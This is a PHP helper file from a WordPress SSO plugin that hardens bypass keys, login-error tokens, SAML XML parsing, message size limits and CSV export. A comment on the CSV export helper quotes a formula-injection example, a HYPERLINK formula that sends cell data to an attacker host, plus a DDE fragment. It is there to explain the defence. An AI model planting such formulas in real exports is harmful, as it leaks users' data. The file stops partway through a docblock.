<?php
/**
 * Shared utility functions for Open Access SSO.
 *
 * All functions are in the global namespace with the `oasso_` prefix so they
 * can be called from any context without an `use` statement.
 *
 * @package OpenAccessSSO
 * @since   1.0.0
 */

// Prevent direct access.
if ( ! defined( 'ABSPATH' ) ) {
	exit;
}

/*
|--------------------------------------------------------------------------
| Generic Option Helpers
|--------------------------------------------------------------------------
|
| Thin wrappers around the WordPress Options API that automatically apply
| the `oasso_` prefix to every key, keeping the rest of the codebase free
| from magic prefix strings.
|
*/

if ( ! defined( 'OASSO_CLOCK_SKEW_MAX' ) ) {
	/**
	 * Largest accepted clock skew tolerance, in seconds.
	 *
	 * @since 3.1.2
	 */
	define( 'OASSO_CLOCK_SKEW_MAX', 600 );
}

/**
 * Retrieve a plugin option.
 *
 * @since 1.0.0
 *
 * @param string $key     Option key (without the `oasso_` prefix).
 * @param mixed  $default Value to return when the option does not exist.
 *
 * @return mixed
 */
function oasso_get_option( $key, $default = null ) {
	return get_option( 'oasso_' . $key, $default );
}

/**
 * Update (or create) a plugin option.
 *
 * @since 1.0.0
 *
 * @param string $key   Option key (without the `oasso_` prefix).
 * @param mixed  $value The value to store.
 *
 * @return bool True if the option was updated, false otherwise.
 */
function oasso_update_option( $key, $value ) {
	return update_option( 'oasso_' . $key, $value );
}

/**
 * Delete a plugin option.
 *
 * @since 1.0.0
 *
 * @param string $key Option key (without the `oasso_` prefix).
 *
 * @return bool True if the option was deleted, false otherwise.
 */
function oasso_delete_option( $key ) {
	return delete_option( 'oasso_' . $key );
}

/*
|--------------------------------------------------------------------------
| Settings Array Helpers
|--------------------------------------------------------------------------
|
| The `oasso_settings` option stores a serialised array of global plugin
| settings. These helpers read/write individual keys within that array
| without overwriting unrelated keys.
|
*/

/**
 * Read a single key from the `oasso_settings` array.
 *
 * @since 1.0.0
 *
 * @param string $key     The settings key to retrieve.
 * @param mixed  $default Value to return if the key is not set.
 *
 * @return mixed
 */
function oasso_get_setting( $key, $default = null ) {
	$settings = get_option( 'oasso_settings', array() );

	if ( ! is_array( $settings ) ) {
		return $default;
	}

	return array_key_exists( $key, $settings ) ? $settings[ $key ] : $default;
}

/**
 * Update a single key within the `oasso_settings` array.
 *
 * Only the specified key is changed; all other keys are preserved.
 *
 * @since 1.0.0
 *
 * @param string $key   The settings key to update.
 * @param mixed  $value The new value.
 *
 * @return bool True on success, false on failure.
 */
function oasso_update_setting( $key, $value ) {
	$settings = get_option( 'oasso_settings', array() );

	if ( ! is_array( $settings ) ) {
		$settings = array();
	}

	$settings[ $key ] = $value;

	return update_option( 'oasso_settings', $settings );
}

/*
|--------------------------------------------------------------------------
| Module Helpers
|--------------------------------------------------------------------------
*/

/**
 * Check whether a given module is enabled in the plugin settings.
 *
 * @since 1.0.0
 *
 * @param string $module_slug The module slug (e.g. 'role_mapping', 'woocommerce').
 *
 * @return bool
 */
function oasso_is_module_enabled( $module_slug ) {
	$enabled = oasso_get_setting( 'enabled_modules', array() );

	if ( ! is_array( $enabled ) ) {
		return false;
	}

	return in_array( $module_slug, $enabled, true );
}

/**
 * Print a warning on a module's settings tab while that module is disabled.
 *
 * A module's tab stays reachable when the module is switched off, and its
 * form still saves, but nothing reads the saved values. Without this an
 * administrator can configure restrictions or role rules and believe they
 * are in force. Prints nothing when the module is enabled.
 *
 * @since 3.1.3
 *
 * @param string $module_slug The module slug (e.g. 'page_restriction').
 * @param string $message     Already-translated sentence saying what is not
 *                            in effect on this tab. Escaped here.
 *
 * @return void
 */
function oasso_render_module_disabled_notice( $module_slug, $message ) {
	if ( oasso_is_module_enabled( $module_slug ) ) {
		return;
	}

	// The fragment jumps straight to the "Enabled Modules" card.
	$dashboard_url = admin_url( 'admin.php?page=open-access-sso#oasso-modules' );

	// The "inline" class keeps the notice where it is printed; WordPress
	// otherwise moves notices to the top of the screen, away from the form.
	?>
	<div class="notice notice-warning inline oasso-module-disabled-notice">
		<p>
			<strong><?php esc_html_e( 'This module is disabled.', 'open-access-sso' ); ?></strong>
			<?php echo esc_html( $message ); ?>
			<a href="<?php echo esc_url( $dashboard_url ); ?>"><?php esc_html_e( 'Enable it on the Dashboard', 'open-access-sso' ); ?></a>
		</p>
	</div>
	<?php
}

/*
|--------------------------------------------------------------------------
| IdP Helpers
|--------------------------------------------------------------------------
*/

/**
 * Retrieve the configuration array for a specific Identity Provider.
 *
 * @since 1.0.0
 * @since 3.0.0 Delegates to IdP_Config::get() instead of reading the option
 *              raw. Since 2.8.0 the per-IdP option can hold an encrypted
 *              client_secret, so every read has to go through the accessor
 *              or callers (including Protocol_Registry::for_idp(), which
 *              reads through this helper) would receive ciphertext.
 *
 * @param string $slug The IdP slug.
 *
 * @return mixed The IdP configuration array, or false if not found.
 */
function oasso_get_idp_config( $slug ) {
	$config = ( new \OpenAccessSSO\IdP_Config() )->get( (string) $slug );

	// Keep the false-on-missing return: existing callers test it loosely
	// (e.g. `if ( ! oasso_get_idp_config( $slug ) )`), and changing that is a
	// behaviour change this task has no reason to make.
	return null === $config ? false : $config;
}

/**
 * The clock skew tolerance in seconds, bounded.
 *
 * Every timing check in the plugin (assertion expiry and freshness, ID-token
 * times, logout-request age, replay windows) widens by this value. The
 * settings form has always limited it to 600, but only in the browser; a
 * larger number could arrive through an import or a direct save, and at a
 * skew of hours or days none of those checks means anything. The bound is
 * applied where the value is read, so a stored out-of-range value is harmless.
 *
 * @since 3.1.2
 *
 * @return int Seconds, 0 to OASSO_CLOCK_SKEW_MAX.
 */
function oasso_get_clock_skew(): int {
	return max( 0, min( OASSO_CLOCK_SKEW_MAX, (int) oasso_get_setting( 'clock_skew', 120 ) ) );
}

/**
 * Retrieve the ordered list of configured IdP slugs.
 *
 * @since 1.0.0
 *
 * @return string[] Array of IdP slugs.
 */
function oasso_get_idp_list() {
	$list = get_option( 'oasso_idp_list', array() );

	return is_array( $list ) ? $list : array();
}

/*
|--------------------------------------------------------------------------
| Sanitisation Helpers
|--------------------------------------------------------------------------
*/

/**
 * Sanitise a string into a valid slug (lowercase alphanumeric + hyphens).
 *
 * @since 1.0.0
 *
 * @param string $input Raw input string.
 *
 * @return string Sanitised slug.
 */
function oasso_sanitize_slug( $input ) {
	$slug = strtolower( trim( $input ) );
	$slug = preg_replace( '/[^a-z0-9-]/', '-', $slug );
	$slug = preg_replace( '/-+/', '-', $slug );
	$slug = trim( $slug, '-' );

	return $slug;
}

/**
 * Determine whether a user-meta key carries privilege, session, or SSO-identity
 * meaning and must therefore never be written from IdP-supplied attributes.
 *
 * Blocks three groups:
 *  - the capabilities/user_level keys (single-site `{$prefix}capabilities` /
 *    `{$prefix}user_level` and the multisite `wp_<blog>_capabilities` /
 *    `wp_<blog>_user_level` forms), regardless of the site's table prefix;
 *  - `session_tokens`;
 *  - `oasso_name_id` and `oasso_idp`, which together decide which WordPress
 *    account an incoming assertion resolves to.
 *
 * Mapping an SSO attribute onto any of these would let a compromised IdP
 * overwrite a user's roles, sessions, or SSO identity on login.
 *
 * The denylist is checked at the admin save and again at the login-time write.
 * The write-time check is the authoritative one: it is the only point every
 * stored rule must pass, including rules that reached the config by another
 * route such as a settings import.
 *
 * The two identity keys are matched exactly rather than by an `oasso_` prefix,
 * deliberately — mapping an attribute onto other plugin-adjacent meta remains
 * legitimate.
 *
 * @since 2.1.5
 * @since 3.0.1 Also blocks the identity keys `oasso_name_id` and `oasso_idp`.
 * @since 3.1.1 Also blocks the session hints `oasso_session_index`,
 *              `oasso_oidc_id_token` and the attribute snapshot `oasso_saml_attrs`.
 *
 * @param string $key The meta key (typically already passed through sanitize_key).
 *
 * @return bool True if the key is privilege, session, or identity storage and must be refused.
 */
function oasso_is_protected_meta_key( $key ) {
	$key = strtolower( (string) $key );

	if ( 'session_tokens' === $key ) {
		return true;
	}

	// The plugin's own identity keys. Together, oasso_name_id + oasso_idp are
	// the key deciding which WordPress account an assertion resolves to.
	// Attribute mapping runs at oasso_apply_attributes, AFTER
	// process_sso_login() writes the identity, so without this a
	// `meta:oasso_name_id` rule would let the IdP re-point an existing account
	// on every login. Two exact keys, deliberately not a blanket oasso_*
	// denylist — mapping to plugin-adjacent meta stays legitimate.
	if ( 'oasso_name_id' === $key || 'oasso_idp' === $key ) {
		return true;
	}

	// The per-login session hints, written in the same pre-mapping step as
	// the identity keys. Not account resolution — but oasso_session_index
	// becomes the SessionIndex in our outbound LogoutRequest and
	// oasso_oidc_id_token the id_token_hint, so a mapped attribute could
	// quietly break single logout. Still exact keys, still not oasso_*.
	if ( 'oasso_session_index' === $key || 'oasso_oidc_id_token' === $key || 'oasso_saml_attrs' === $key ) {
		return true;
	}

	$wpdb   = $GLOBALS['wpdb'] ?? null;
	$prefix = ( $wpdb && ! empty( $wpdb->prefix ) ) ? strtolower( (string) $wpdb->prefix ) : 'wp_';
	// base_prefix is the network-wide stem on multisite (e.g. "mysite_"); the
	// per-subsite caps key is "{base_prefix}{blog_id}_capabilities". Fall back
	// to the active prefix, then to the default.
	$base = ( $wpdb && ! empty( $wpdb->base_prefix ) ) ? strtolower( (string) $wpdb->base_prefix ) : $prefix;

	// Exact single-site forms for the active prefix.
	if ( $key === $prefix . 'capabilities' || $key === $prefix . 'user_level' ) {
		return true;
	}

	// Prefix-aware single + multisite forms: {base}capabilities,
	// {base}{blog}_capabilities, and the user_level equivalents.
	if ( 1 === preg_match( '/^' . preg_quote( $base, '/' ) . '(\d+_)?(capabilities|user_level)$/', $key ) ) {
		return true;
	}

	// Literal wp_ fallback (defense-in-depth — covers a default install
	// regardless of $wpdb state): wp_capabilities, wp_<blog>_user_level, …
	return 1 === preg_match( '/^wp_(\d+_)?(capabilities|user_level)$/', $key );
}

/*
|--------------------------------------------------------------------------
| Path / URL Helpers
|--------------------------------------------------------------------------
*/

/**
 * Build a full URL to a file within the plugin directory.
 *
 * @since 1.0.0
 *
 * @param string $path Relative path inside the plugin folder.
 *
 * @return string Absolute URL.
 */
function oasso_plugin_url( $path = '' ) {
	return OASSO_PLUGIN_URL . ltrim( $path, '/' );
}

/**
 * Build a full filesystem path to a file within the plugin directory.
 *
 * @since 1.0.0
 *
 * @param string $path Relative path inside the plugin folder.
 *
 * @return string Absolute filesystem path.
 */
function oasso_plugin_dir( $path = '' ) {
	return OASSO_PLUGIN_DIR . ltrim( $path, '/' );
}

/**
 * Storage tag marking a bypass key as a one-way verifier rather than cleartext.
 *
 * Mirrors H5's `ossa$v1$` convention. The tag makes "already hashed"
 * unambiguous, which is what lets the upgrade migration and the settings
 * import both be idempotent, and it leaves room for an `h2` if the hashing
 * ever needs to change.
 *
 * @since 3.1.0
 */
const OASSO_BYPASS_KEY_TAG = 'oasso$h1$';

/**
 * Hash a bypass key for storage.
 *
 * Uses PHP's native password_hash() rather than wp_hash_password(). The
 * WordPress wrapper routes the comparison through the `check_password`
 * filter, which would hand any other plugin a hook on our break-glass check,
 * and on the declared WordPress 6.0 floor it is still phpass portable-MD5.
 * The plugin's PHP 8.1 floor makes the native call always available and
 * filter-free.
 *
 * Verification stays format-agnostic — password_verify() reads the algorithm
 * out of the stored string — so a future change to PHP's default needs no
 * migration.
 *
 * Note bcrypt truncates at 72 bytes. At the enforced 24-character minimum and
 * the 32-character generated length that is immaterial.
 *
 * @since 3.1.0
 *
 * @param string $plaintext Raw key. An empty string means "URL bypass disabled".
 *
 * @return string Tagged verifier, or '' when $plaintext is empty.
 */
function oasso_hash_bypass_key( string $plaintext ): string {
	if ( '' === $plaintext ) {
		return '';
	}

	return OASSO_BYPASS_KEY_TAG . password_hash( $plaintext, PASSWORD_DEFAULT );
}

/**
 * Whether a stored bypass-key value is already a tagged verifier.
 *
 * @since 3.1.0
 *
 * @param string $stored Stored setting value.
 *
 * @return bool
 */
function oasso_bypass_key_is_hashed( string $stored ): bool {
	return 0 === strncmp( $stored, OASSO_BYPASS_KEY_TAG, strlen( OASSO_BYPASS_KEY_TAG ) );
}

/**
 * Verify a candidate key against a specific stored value.
 *
 * Split out from oasso_verify_bypass_key() so the migration and the tests can
 * check a value that is not (or not yet) the one in the option row.
 *
 * @since 3.1.0
 *
 * @param string $candidate Key supplied by the caller.
 * @param string $stored    Stored setting value, tagged or legacy plaintext.
 *
 * @return bool
 */
function oasso_verify_bypass_key_against( string $candidate, string $stored ): bool {
	if ( '' === $stored || '' === $candidate ) {
		return false;
	}

	if ( oasso_bypass_key_is_hashed( $stored ) ) {
		return password_verify( $candidate, substr( $stored, strlen( OASSO_BYPASS_KEY_TAG ) ) );
	}

	// Legacy cleartext: the plugin files have been upgraded but the migration
	// has not run yet (the upgrade routine is inside is_admin(), so it lands
	// on the first wp-admin request, not at file-replacement time). Tolerated
	// so the break-glass hatch survives that window; it disappears on its own
	// once every install has migrated.
	return hash_equals( $stored, $candidate );
}

/**
 * Verify a candidate against the configured bypass key.
 *
 * @since 3.1.0
 *
 * @param string $candidate Key supplied in the URL.
 *
 * @return bool
 */
function oasso_verify_bypass_key( string $candidate ): bool {
	return oasso_verify_bypass_key_against(
		$candidate,
		(string) oasso_get_setting( 'bypass_secret_key', '' )
	);
}

/**
 * Derive the signed value of the `oasso_bypass` cookie.
 *
 * SOLE construction site. The verify side and the issue side of this cookie
 * are the same HMAC on opposite ends of its life; when they lived as two
 * inline copies, changing one would have silently broken the cookie bypass.
 * Both callers must keep going through here.
 *
 * Derives from the STORED value verbatim — tagged hash or legacy plaintext —
 * so it never needs the key itself. A consequence, accepted in the design:
 * the stored value changes at migration, so cookies issued before it stop
 * validating and the admin re-presents the key once. Bypass sessions are
 * short-lived emergency states, so that is a one-time re-entry rather than a
 * lockout, and the OASSO_BYPASS constant is unaffected either way.
 *
 * @since 3.1.0
 *
 * @return string HMAC-SHA256 hex digest, or '' when no key is configured.
 */
function oasso_bypass_cookie_value(): string {
	$stored = (string) oasso_get_setting( 'bypass_secret_key', '' );

	if ( '' === $stored ) {
		return '';
	}

	return hash_hmac( 'sha256', 'oasso_bypass', $stored . wp_salt( 'auth' ) );
}

/**
 * Check whether the force-SSO bypass is currently active.
 *
 * Returns true when any of the following conditions are met:
 *  1. The OASSO_BYPASS constant is defined and truthy in wp-config.php.
 *  2. A valid signed oasso_bypass cookie is present (includes cookies
 *     set in the current request via $_COOKIE superglobal).
 *
 * This is used by both the login-page force-SSO handler and the
 * page restrictor "require login for all pages" feature.
 *
 * @since 1.0.0
 *
 * @return bool
 */
function oasso_is_bypass_active(): bool {
	// 1. Emergency constant bypass.
	if ( defined( 'OASSO_BYPASS' ) && OASSO_BYPASS ) {
		return true;
	}

	// 2. Signed cookie bypass.
	if ( isset( $_COOKIE['oasso_bypass'] ) ) { // phpcs:ignore WordPress.Security.ValidatedSanitizedInput.InputNotSanitized
		$expected = oasso_bypass_cookie_value();

		if ( '' !== $expected
			&& hash_equals( $expected, wp_unslash( $_COOKIE['oasso_bypass'] ) ) ) { // phpcs:ignore WordPress.Security.ValidatedSanitizedInput.InputNotSanitized
			return true;
		}
	}

	// 3. Query-string bypass key — works on any URL (not just wp-login.php).
	//    Sets a signed cookie so subsequent requests are bypassed automatically.
	//    Accepted as a top-level query param AND as a nested parameter inside
	//    redirect_to: WordPress's auth_redirect() strips query params off a
	//    wp-admin URL and stuffs them into redirect_to when bouncing the user
	//    to wp-login.php, so the key only reaches us via redirect_to when an
	//    admin hits /wp-admin/?oasso_bypass_key=... directly. The value is
	//    still verified against the stored one-way verifier via
	//    oasso_verify_bypass_key() and is subject to the per-IP rate limit
	//    below, so redirect_to isn't a smuggling surface.
	// phpcs:ignore WordPress.Security.NonceVerification.Recommended
	$bypass_key_value = isset( $_GET['oasso_bypass_key'] )
		? sanitize_text_field( wp_unslash( $_GET['oasso_bypass_key'] ) ) // phpcs:ignore WordPress.Security.NonceVerification.Recommended
		: '';

	if ( '' === $bypass_key_value && isset( $_GET['redirect_to'] ) ) { // phpcs:ignore WordPress.Security.NonceVerification.Recommended
		$redirect_url = esc_url_raw( wp_unslash( $_GET['redirect_to'] ) ); // phpcs:ignore WordPress.Security.NonceVerification.Recommended
		$query_string = wp_parse_url( $redirect_url, PHP_URL_QUERY );
		if ( is_string( $query_string ) && '' !== $query_string ) {
			$parsed_query = array();
			parse_str( $query_string, $parsed_query );
			if ( ! empty( $parsed_query['oasso_bypass_key'] ) ) {
				$bypass_key_value = sanitize_text_field( (string) $parsed_query['oasso_bypass_key'] );
			}
		}
	}

	if ( '' === $bypass_key_value ) {
		return false;
	}

	// Only whether a key is configured — the plaintext is never held here.
	if ( '' === (string) oasso_get_setting( 'bypass_secret_key', '' ) ) {
		return false;
	}

	// Rate-limit failed bypass-key attempts per IP to frustrate brute force.
	// Window: 15 minutes / 20 attempts. A legitimate admin will rarely hit
	// this; an attacker hammering the key will.
	$ip         = isset( $_SERVER['REMOTE_ADDR'] ) ? sanitize_text_field( wp_unslash( $_SERVER['REMOTE_ADDR'] ) ) : '';
	$rate_key   = 'oasso_bypass_rl_' . md5( (string) $ip );
	$attempts   = (int) get_transient( $rate_key );
	if ( $attempts >= 20 ) {
		return false;
	}

	if ( ! oasso_verify_bypass_key( $bypass_key_value ) ) {
		set_transient( $rate_key, $attempts + 1, 15 * 60 );
		return false;
	}

	$cookie_value = oasso_bypass_cookie_value();
	if ( ! headers_sent() ) {
		setcookie( 'oasso_bypass', $cookie_value, 0, COOKIEPATH, COOKIE_DOMAIN, is_ssl(), true );
	}
	// Populate $_COOKIE so the bypass works in the same request.
	$_COOKIE['oasso_bypass'] = $cookie_value; // phpcs:ignore WordPress.Security.ValidatedSanitizedInput.InputNotSanitized
	return true;
}

/*
|--------------------------------------------------------------------------
| Signed login-error tokens
|--------------------------------------------------------------------------
|
| A failed SSO redirects to wp-login.php to show the reason. The Force-SSO
| login gate must let that page render (otherwise it would bounce straight
| back to the IdP in a loop), but it must NOT trust a raw, attacker-supplied
| ?oasso_error= param to decide "we are legitimately post-failure". So the
| plugin signs the error param (HMAC keyed on wp_salt('auth'), short TTL);
| only a token this plugin produced, recently, is honoured.
|
*/

if ( ! defined( 'OASSO_LOGIN_ERROR_TTL' ) ) {
	// Seconds a signed login-error token stays valid. Comfortably covers an
	// IdP failure round-trip; short enough that a captured URL is not reusable.
	define( 'OASSO_LOGIN_ERROR_TTL', 120 );
}

/**
 * Compute the HMAC signature for a login-error token.
 *
 * @since 2.2.0
 *
 * @param string $message Raw (un-encoded) error message.
 * @param int    $expiry  Unix timestamp after which the token is invalid.
 *
 * @return string Hex HMAC-SHA256.
 */
function oasso_sign_login_error( string $message, int $expiry ): string {
	return hash_hmac( 'sha256', $message . '|' . $expiry, wp_salt( 'auth' ) );
}

/**
 * Build a wp-login.php URL carrying a signed, short-lived error token.
 *
 * The query string is assembled explicitly with a single rawurlencode layer on
 * the message (the signature and expiry are already URL-safe), so the bytes
 * signed here are exactly the bytes oasso_verify_login_error_token() reads back
 * after PHP's one-pass $_GET decode. Building the string directly (rather than
 * via add_query_arg) keeps the producer/verifier round-trip deterministic and
 * independent of WordPress's query-encoding behaviour.
 *
 * @since 2.2.0
 *
 * @param string $message Raw error message to display on the login page.
 *
 * @return string
 */
function oasso_login_error_url( string $message ): string {
	$expiry = time() + OASSO_LOGIN_ERROR_TTL;

	$query = 'oasso_error=' . rawurlencode( $message )
		. '&oasso_err_exp=' . $expiry
		. '&oasso_err_sig=' . oasso_sign_login_error( $message, $expiry );

	$base = wp_login_url();
	$sep  = ( false !== strpos( $base, '?' ) ) ? '&' : '?';

	return $base . $sep . $query;
}

/**
 * Validate the signed login-error token on the current request.
 *
 * Returns the sanitized message only when oasso_error, oasso_err_exp and
 * oasso_err_sig are all present, the signature matches (constant-time), and
 * the token has not expired. Returns null otherwise — a raw/forged/expired
 * param is treated as "no error".
 *
 * @since 2.2.0
 *
 * @return string|null
 */
function oasso_verify_login_error_token(): ?string {
	// phpcs:disable WordPress.Security.NonceVerification.Recommended, WordPress.Security.ValidatedSanitizedInput.InputNotSanitized -- not a nonce flow; integrity is enforced by the HMAC hash_equals() below (a signature is stronger than sanitization) and the message is sanitize_text_field()'d at the point of display (the return). Mirrors oasso_is_bypass_active()'s HMAC-checked reads. The raw bytes MUST feed the HMAC unchanged so the producer/verifier round-trip holds.
	if ( empty( $_GET['oasso_error'] ) || empty( $_GET['oasso_err_sig'] ) || empty( $_GET['oasso_err_exp'] ) ) {
		return null;
	}

	// Sign/verify over the raw decoded bytes ($_GET is URL-decoded once by PHP),
	// matching what oasso_sign_login_error() signed on the producer side.
	$message = (string) wp_unslash( $_GET['oasso_error'] );
	$expiry  = (int) $_GET['oasso_err_exp'];
	$sig     = (string) wp_unslash( $_GET['oasso_err_sig'] );
	// phpcs:enable WordPress.Security.NonceVerification.Recommended, WordPress.Security.ValidatedSanitizedInput.InputNotSanitized

	if ( $expiry < time() ) {
		return null;
	}

	$expected = oasso_sign_login_error( $message, $expiry );
	if ( ! hash_equals( $expected, $sig ) ) {
		return null;
	}

	// Sanitize only for display; the integrity check ran over the raw bytes.
	return sanitize_text_field( $message );
}

/*
|--------------------------------------------------------------------------
| Safe XML Parsing
|--------------------------------------------------------------------------
|
| Every SAML/XML document that enters the plugin from an IdP is parsed
| through oasso_parse_xml_safely() so the hardening below is applied
| uniformly and the IdP-facing parse sites cannot drift apart.
|
*/

/**
 * Parse an untrusted XML string into a DOMDocument, rejecting any DOCTYPE/DTD.
 *
 * libxml >= 2.9 (the plugin's PHP 8.1+ floor) does not load *external* entities
 * and LIBXML_NONET blocks network access, so classic XXE is already prevented.
 * It does NOT, however, block *internal* entity expansion: a single
 * `<!ENTITY a "...10KB...">` referenced tens of thousands of times inside an
 * element is stored cheaply by loadXML() (entities are not substituted without
 * LIBXML_NOENT) but expands to hundreds of MB the first time the node text is
 * read — an unauthenticated memory-exhaustion DoS at the public ACS and SLO
 * endpoints (CWE-776; see SECURITY-AUDIT-2026-06-17 finding #1).
 *
 * Because no SAML protocol message or metadata document legitimately needs a
 * DOCTYPE, we reject any document that declares one — both by scanning the raw
 * bytes before parsing (fast path) and by checking DOMDocument::$doctype after
 * parsing (catches encodings the byte scan would miss, e.g. UTF-16). The
 * post-parse check is safe because loadXML() does not substitute entities, so
 * rejection happens before any textContent read can detonate the bomb.
 *
 * @since 2.1.3
 *
 * @param string $xml Raw XML string (already base64-decoded / inflated).
 *
 * @return \DOMDocument The parsed document.
 *
 * @throws \RuntimeException If the input is empty, declares a DOCTYPE, or is not well-formed XML.
 */
function oasso_parse_xml_safely( string $xml ): \DOMDocument {
	if ( '' === trim( $xml ) ) {
		throw new \RuntimeException( esc_html__( 'Empty XML document.', 'open-access-sso' ) );
	}

	// Fast path: reject a DOCTYPE before parsing. The keyword is matched
	// case-insensitively, though XML itself requires uppercase, to be defensive.
	if ( preg_match( '/<!DOCTYPE/i', $xml ) ) {
		throw new \RuntimeException( esc_html__( 'XML DOCTYPE declarations are not allowed.', 'open-access-sso' ) );
	}

	$prev_use_errors = libxml_use_internal_errors( true );

	$doc    = new \DOMDocument();
	$loaded = $doc->loadXML( $xml, LIBXML_NONET );

	$errors = libxml_get_errors();
	libxml_clear_errors();
	libxml_use_internal_errors( $prev_use_errors );

	// Reject on parse failure, any libxml error, or a DOCTYPE that slipped past
	// the byte scan. loadXML() does not expand entities, so this runs before any
	// node-text read could trigger an expansion.
	if ( false === $loaded || ! empty( $errors ) || null !== $doc->doctype ) {
		throw new \RuntimeException( esc_html__( 'Failed to parse XML document.', 'open-access-sso' ) );
	}

	return $doc;
}

/*
|--------------------------------------------------------------------------
| SAML Message Size / DEFLATE-Bomb Limits
|--------------------------------------------------------------------------
|
| The public ACS and SLO endpoints accept unauthenticated SAML messages from
| the network. Without a bound, two cheap inputs can exhaust a PHP worker
| BEFORE any signature check runs (SECURITY-AUDIT-2026-06-17, merged Medium
| finding, CWE-409):
|
|   1. A very large (but DOCTYPE-free) base64 SAMLResponse/SAMLRequest — the
|      base64-decode and, on the POST binding, the XML parse allocate in
|      proportion to its size.
|   2. A DEFLATE "decompression bomb" on the redirect binding — a ~1 KB blob
|      that gzinflate()s to hundreds of MB.
|
| Real SAML messages are a few KB; the largest signed + encrypted SSO Response
| stays well under the cap below. Both limits share one filterable ceiling.
|
*/

/**
 * Maximum byte length permitted for a SAML message, in any representation
 * (raw base64, or post-DEFLATE-inflate output).
 *
 * @since 2.1.3
 *
 * @return int Positive byte count.
 */
function oasso_max_saml_message_bytes(): int {
	// 256 KB — generously above any legitimate SAML message, small enough to
	// bound a worker's memory. Filterable for the rare IdP that exceeds it.
	$default = 256 * 1024;
	$max     = (int) apply_filters( 'oasso_max_saml_message_bytes', $default );

	return $max > 0 ? $max : $default;
}

/**
 * Whether a raw (base64) SAML message exceeds the size cap.
 *
 * Called at the decode choke points BEFORE base64_decode() so an oversized
 * message is rejected without being decoded or parsed.
 *
 * @since 2.1.3
 *
 * @param string $raw Raw base64 SAMLResponse/SAMLRequest value.
 *
 * @return bool True if the message is larger than the cap.
 */
function oasso_saml_message_too_large( string $raw ): bool {
	return strlen( $raw ) > oasso_max_saml_message_bytes();
}

/**
 * Inflate a DEFLATE (redirect-binding) SAML message with a bounded output.
 *
 * gzinflate()'s length argument caps zlib's output buffer, so a decompression
 * bomb is rejected without ever allocating its full expansion (empirically a
 * 500 MB-expanding bomb stays at ~6 MB peak vs ~1 GB uncapped). We request one
 * byte past the cap so that a PHP build which truncates — rather than returning
 * false — on overflow is still caught by the strlen() check.
 *
 * @since 2.1.3
 *
 * @param string $data Raw DEFLATE-compressed bytes (already base64-decoded).
 *
 * @return string|false The inflated message, or false if the stream is invalid,
 *                      empty, or its output would exceed the cap.
 */
function oasso_gzinflate_safely( string $data ) {
	$max = oasso_max_saml_message_bytes();

	// The $max + 1 length argument is LOAD-BEARING: it caps zlib's output buffer
	// so a bomb is never fully allocated. Removing it (relying on the strlen check
	// alone) would let gzinflate allocate the entire expansion first, reintroducing
	// the CWE-409 DoS. SamlMessageSizeTest::test_bomb_inflation_is_memory_bounded
	// enforces this in a memory-capped child process — do not drop the length arg.
	// phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged -- gzinflate warns on a malformed stream; we treat that as a normal "not inflatable" result.
	$inflated = @gzinflate( $data, $max + 1 );

	if ( false === $inflated || '' === $inflated || strlen( $inflated ) > $max ) {
		return false;
	}

	return $inflated;
}

/*
|--------------------------------------------------------------------------
| Safe Inline-Script JSON
|--------------------------------------------------------------------------
*/

/**
 * Encode data as JSON safe to embed directly inside an inline <script> block.
 *
 * Some admin views echo IdP-supplied values (e.g. SAML attribute *names* captured
 * by a Test Connection) into an inline script as a JS object. A value containing
 * `</script>` — or `<`, `>`, `&`, `'`, `"` — could otherwise break out of the
 * script element (stored DOM XSS, SECURITY-AUDIT-2026-06-17 finding). The
 * JSON_HEX_* flags hex-escape exactly those characters (`<` -> `<`, etc.);
 * forward slashes are escaped by default (no JSON_UNESCAPED_SLASHES), so
 * `</script>` becomes `<\/script>`. The encoding is lossless: JSON.parse
 * yields the original value, so downstream matching against the name is unchanged.
 *
 * @since 2.1.3
 *
 * @param mixed $data Any JSON-encodable value.
 *
 * @return string JSON string with no raw `< > & ' "` (or `false` on encode failure,
 *                matching wp_json_encode).
 */
function oasso_inline_json( $data ) {
	return wp_json_encode( $data, JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT );
}

/*
|--------------------------------------------------------------------------
| Safe CSV Export
|--------------------------------------------------------------------------
*/

/**
 * Neutralise a value so a spreadsheet cannot interpret it as a formula.
 *
 * The audit-log CSV export (see {@see \OpenAccessSSO\Audit_Log::export_csv()})
 * can carry IdP-influenceable strings: the `username` of a failed/denied login is
 * the raw SAML NameID/email, plus free-form `message` and JSON `context`. Excel,
 * LibreOffice Calc, and Google Sheets treat a cell whose first character is `=`,
 * `+`, `-`, `@`, or a leading TAB (0x09) / CR (0x0D) as a formula and auto-execute
 * it (CSV injection, CWE-1236) — e.g. `=HYPERLINK("http://attacker/?d="&A1,"x")`
 * exfiltrates a neighbouring cell, and `=cmd|...` can attempt DDE on the admin's
 * workstation. The full-width Unicode variants (＝ ＋ － ＠) are covered too, since
 * Excel folds them to the ASCII triggers on cell input in some locales.
 * WordPress's sanitize_text_field() strips tags but leaves those leading
 * characters intact, so we prefix any such cell with a single quote (') — the
 * canonical OWASP marker that forces the whole cell to be read as literal text.
 * Benign cells are returned byte-identical; the guard is reversible (drop the one
 * leading quote) so the data is not lost.
 *
 * @since 2.1.3
 *
 * @param mixed $value Raw cell value (cast to string).
 *
 * @return string The value, prefixed with `'` when it begins with a formula trigger.
 */
function oasso_csv_neutralize_cell( $value ): string {
	$value = (string) $value;

	if ( '' === $value ) {
		return $value;
	}

	// A spreadsheet keys on the leading character. Guard the ASCII triggers
	// (= + - @, leading TAB/CR) AND their full-width Unicode variants — Excel
	// folds full-width to half-width on cell input in some locales (documented by
	// OWASP/WSTG), so a NameID like "＝HYPERLINK(...)" would otherwise execute.
	// strncmp matches a leading byte sequence, so it covers the 3-byte chars too.
	$triggers = array(
		'=', '+', '-', '@', "\t", "\r",
		"\xEF\xBC\x9D", // ＝ U+FF1D fullwidth equals
		"\xEF\xBC\x8B", // ＋ U+FF0B fullwidth plus
		"\xEF\xBC\x8D", // － U+FF0D fullwidth hyphen-minus
		"\xEF\xBC\xA0", // ＠ U+FF20 fullwidth commercial at
	);

	foreach ( $triggers as $trigger ) {
		if ( 0 === strncmp( $value, $trigger, strlen( $trigger ) ) ) {
			return "'" . $value;
		}
	}

	return $value;
}

/*
|--------------------------------------------------------------------------
| Minimum Duration Enforcement
|--------------------------------------------------------------------------
*/

/**
 * How much longer a failure path must take to reach a minimum duration.
 *
 * Split from the sleep itself so the arithmetic can be unit-tested without a test
 * that actually sleeps. Returns microseconds, ready for usleep().
 *
